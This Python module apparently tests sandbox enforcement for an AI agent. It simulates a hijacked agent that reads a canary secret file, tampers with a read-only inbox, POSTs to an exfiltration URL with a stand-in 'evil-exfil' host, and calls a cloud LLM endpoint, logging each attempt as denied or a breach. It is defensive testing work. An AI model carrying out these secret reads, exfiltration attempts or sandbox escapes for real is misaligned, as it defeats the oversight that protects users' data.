"""Live 4-domain OpenShell / Sandbox enforcement prover (FS, Network, Process, Inference)."""

from __future__ import annotations

import errno
import os
from pathlib import Path
from typing import Any, Dict, List
from unittest import mock
from urllib.parse import urlparse

import requests

from openclaw.skills.audit_chain import (
    VALID_NETWORK_PROOF_MODES,
    TamperEvidentAuditLog,
    diff_tx_bytes,
    inspect_network_proof,
    inspect_process_hardening,
)
from openclaw.skills.nda_analyzer import _try_loopback_llm_review

CLOUD_LLM_PROBE_URL = "https://api.openai.com/v1/chat/completions"
_RO_ERRNOS = frozenset({errno.EROFS, errno.EACCES, errno.EPERM})


def execute_attack_probes(
    audit: TamperEvidentAuditLog,
    canary_path: Path,
    canary_token: str,
    inbox_path: Path,
    exfil_url: str,
) -> List[Dict[str, Any]]:
    """
    Falsifiably probes all 4 OpenShell security domains when simulating a hijacked agent.

    If a boundary is NOT actually enforced (e.g., running on an unsandboxed host),
    the logger honestly records decision='BREACH' (forcing verify_audit_chain() to fail)
    instead of masking a failure as 'DENY'.
    """
    events: List[Dict[str, Any]] = []

    # Probe 1: Canary secret file read (Domain 1: Filesystem / Landlock)
    try:
        secret_content = canary_path.read_text(encoding="utf-8", errors="replace")
        token_found = bool(canary_token and canary_token in secret_content)
        ev = audit.record(
            domain="filesystem",
            decision="BREACH",
            action="read_canary",
            target=str(canary_path),
            enforcement_layer="UNISOLATED (run inside OpenShell/Docker to deny canary mount)",
            detail=f"Canary file was readable ({len(secret_content)}B); token redacted from logs.",
            egress_bytes_delta=0,
            canary_leaked=token_found,
        )
    except OSError as exc:
        if exc.errno in {errno.ENOENT, errno.EACCES, errno.EPERM}:
            ev = audit.record(
                domain="filesystem",
                decision="DENY",
                action="read_canary",
                target=str(canary_path),
                enforcement_layer="openshell-landlock / container-fs-isolation",
                detail=f"{type(exc).__name__}: {exc}",
                egress_bytes_delta=0,
                canary_leaked=False,
            )
        else:
            ev = audit.record(
                domain="filesystem",
                decision="BREACH",
                action="read_canary",
                target=str(canary_path),
                enforcement_layer="UNVERIFIED (unexpected OSError during canary probe)",
                detail=f"{type(exc).__name__}: {exc}",
                egress_bytes_delta=0,
                canary_leaked=False,
            )
    events.append(ev)

    # Probe 2: Original NDA tamper in read-only inbox (separate write vs unlink cleanup!)
    tamper_target = inbox_path / ".nda_tamper_probe"
    write_succeeded = False
    write_err: OSError | None = None
    try:
        tamper_target.write_text("tampered", encoding="utf-8")
        write_succeeded = True
    except OSError as exc:
        write_err = exc
    finally:
        if write_succeeded:
            try:
                tamper_target.unlink(missing_ok=True)
            except OSError:
                pass

    if write_succeeded:
        ev = audit.record(
            domain="filesystem",
            decision="BREACH",
            action="tamper_nda_inbox",
            target=str(tamper_target),
            enforcement_layer="UNISOLATED (mount /workspace/nda_inbox:ro in OpenShell/Docker)",
            detail="Inbox directory was writable; boundary failed to enforce read-only access.",
            egress_bytes_delta=0,
            canary_leaked=False,
        )
    elif write_err is not None and write_err.errno in _RO_ERRNOS:
        ev = audit.record(
            domain="filesystem",
            decision="DENY",
            action="tamper_nda_inbox",
            target=str(tamper_target),
            enforcement_layer="openshell-landlock / read-only-mount",
            detail=f"{type(write_err).__name__}: {write_err}",
            egress_bytes_delta=0,
            canary_leaked=False,
        )
    else:
        ev = audit.record(
            domain="filesystem",
            decision="BREACH",
            action="tamper_nda_inbox",
            target=str(tamper_target),
            enforcement_layer="UNVERIFIED (non-RO error errno during inbox tamper probe)",
            detail=f"{type(write_err).__name__}: {write_err}" if write_err else "Unknown write error",
            egress_bytes_delta=0,
            canary_leaked=False,
        )
    events.append(ev)

    # Probe 3: External HTTP POST exfiltration + explicit kernel TX proof (Domain 2: Network)
    net_before = inspect_network_proof()
    tx_before = net_before["tx_bytes"]
    parsed = urlparse(exfil_url)
    host = parsed.hostname or "evil-exfil.example.invalid"

    conn_exception: Exception | None = None
    http_status: int | None = None
    try:
        with requests.Session() as sess:
            sess.trust_env = False
            resp = sess.post(
                exfil_url,
                json={"probe": "exfil_attempt_must_fail"},
                timeout=1.5,
                allow_redirects=False,
            )
            http_status = resp.status_code
    except (requests.RequestException, OSError) as exc:
        conn_exception = exc

    net_after = inspect_network_proof()
    tx_after = net_after["tx_bytes"]
    egress_delta, per_iface, counter_anomaly = diff_tx_bytes(tx_before, tx_after)

    modes_match = net_before["proof_mode"] == net_after["proof_mode"]
    proof_valid = (
        modes_match
        and (not counter_anomaly)
        and (net_after["proof_mode"] in VALID_NETWORK_PROOF_MODES)
    )
    zero_byte_verified = proof_valid and egress_delta == 0

    if http_status is not None:
        # Any HTTP response means a connection succeeded outbound (even 403/407 from remote WAF)
        egress_decision = "BREACH"
        egress_detail = f"Outbound HTTP response received (status={http_status}); egress not isolated."
    elif (
        conn_exception is not None
        and isinstance(conn_exception, (requests.exceptions.ConnectionError, OSError))
        and not isinstance(conn_exception, (requests.exceptions.SSLError, requests.exceptions.Timeout))
        and zero_byte_verified
        and net_after["proof_mode"] == "no-external-nic (network_mode:none)"
    ):
        egress_decision = "DENY"
        egress_detail = f"{type(conn_exception).__name__}: {str(conn_exception)[:180]}"
    else:
        egress_decision = "BREACH"
        reason = f"{type(conn_exception).__name__}: {str(conn_exception)[:140]}" if conn_exception else "No error"
        egress_detail = (
            f"Unverified egress block (proof_mode={net_after['proof_mode']}, "
            f"delta={egress_delta}B, anomaly={counter_anomaly}): {reason}"
        )

    ev = audit.record(
        domain="network",
        decision=egress_decision,
        action="http_post_exfil",
        target=exfil_url,
        enforcement_layer="openshell-netns / deny-by-default-egress",
        detail=egress_detail,
        egress_bytes_delta=egress_delta,
        canary_leaked=False,
        extra={
            "target_host": host,
            "proof_mode": net_after["proof_mode"],
            "proof_mode_before": net_before["proof_mode"],
            "non_loopback_interfaces": net_after["non_loopback_interfaces"],
            "tx_bytes_before": tx_before,
            "tx_bytes_after": tx_after,
            "tx_bytes_delta_per_iface": per_iface,
            "counter_anomaly": counter_anomaly,
            "zero_byte_egress_verified": zero_byte_verified,
        },
    )
    events.append(ev)

    # Probe 4: Process hardening check (Domain 3: Process / cap_drop: ALL / NoNewPrivs / Seccomp)
    proc_info = inspect_process_hardening(audit.policy_path)
    ev = audit.record(
        domain="process",
        decision="ALLOW" if proc_info["hardened"] else "BREACH",
        action="verify_process_hardening",
        target="/proc/self/status",
        enforcement_layer="openshell-seccomp / docker-cap-drop-all",
        detail=(
            f"CapEff={proc_info['cap_eff']} | NoNewPrivs={proc_info['no_new_privs']} | "
            f"Seccomp={proc_info['seccomp_mode']} | blocked_bins_present={proc_info['blocked_binaries_present']}"
        ),
        egress_bytes_delta=0,
        canary_leaked=False,
        extra=proc_info,
    )
    events.append(ev)

    # Probe 5: Exercise _try_loopback_llm_review pre-connect guard against cloud endpoint (Domain 4)
    with mock.patch.dict(os.environ, {"CLAWVAULT_LLM_BASE_URL": CLOUD_LLM_PROBE_URL}):
        _, blocked_url, fallback_reason = _try_loopback_llm_review("probe", "probe.pdf")

    if blocked_url == CLOUD_LLM_PROBE_URL and fallback_reason == "non-loopback-endpoint-blocked":
        ev = audit.record(
            domain="inference",
            decision="DENY",
            action="call_cloud_llm",
            target=CLOUD_LLM_PROBE_URL,
            enforcement_layer="clawvault-app-guard (loopback-only pre-connect check)",
            detail="Non-loopback cloud LLM endpoint rejected by _try_loopback_llm_review before HTTP connect.",
            egress_bytes_delta=0,
            canary_leaked=False,
        )
    else:
        ev = audit.record(
            domain="inference",
            decision="BREACH",
            action="call_cloud_llm",
            target=CLOUD_LLM_PROBE_URL,
            enforcement_layer="clawvault-app-guard",
            detail=f"Pre-connect guard failed to block cloud endpoint (blocked={blocked_url}, reason={fallback_reason}).",
            egress_bytes_delta=0,
            canary_leaked=False,
        )
    events.append(ev)

    return events
